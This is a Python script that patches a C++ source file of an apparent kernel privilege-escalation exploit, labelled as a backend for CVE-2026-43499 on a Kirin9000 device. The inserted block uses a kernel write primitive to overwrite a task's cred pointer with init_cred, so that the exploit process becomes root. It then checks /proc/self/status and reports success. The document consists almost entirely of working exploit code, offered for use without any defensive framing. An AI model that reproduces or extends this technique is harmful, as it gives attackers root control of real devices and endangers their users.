#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GLK_L5_SELF: write cred=init_cred at perf's child_task + 0x800 and print the
*exploit process's own* uid before and after (via /proc/self/status).

Rationale: child_task is always a real task_struct (it matched tasks.prev
exactly), so if it belongs to this process we become uid 0 with a single write --
no task walk, no address derivation.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            uintptr_t l5_store_target ='
assert ANCHOR in s

BLOCK = '''            /* Single-write self test: is child_task us? */
            if (std::getenv("GLK_L5_SELF") != nullptr && !l5_oracle) {
                const auto self_uid = [](void) -> long {
                    char b[512] = {0};
                    const int f = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
                    if (f < 0) return -1;
                    const ssize_t g = read(f, b, sizeof(b) - 1);
                    close(f);
                    const char *u = (g > 0) ? strstr(b, "\\nUid:") : nullptr;
                    return (u != nullptr) ? strtol(u + 5, nullptr, 10) : -2;
                };
                pr_info("L5 self: uid before=%ld child_task=0x%016zx\\n",
                        self_uid(), static_cast<size_t>(child_task));
                const bool ok = l5_write(
                    child_task + ghostlock::profile::task_cred_off(),
                    session.addresses.data_alias(
                        session.addresses.init_cred_image_addr()),
                    "L5 self: cred=init_cred");
                pr_info("L5 self: write_ok=%d uid after=%ld\\n",
                        static_cast<int>(ok), self_uid());
                if (self_uid() == 0) {
                    pr_success("L5 self: EXPLOIT PROCESS IS uid 0 AND ALIVE\\n");
                    chain.ever_rooted = 1;
                    return VictimRound::Rooted;
                }
            }

'''
s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_L5_SELF added')
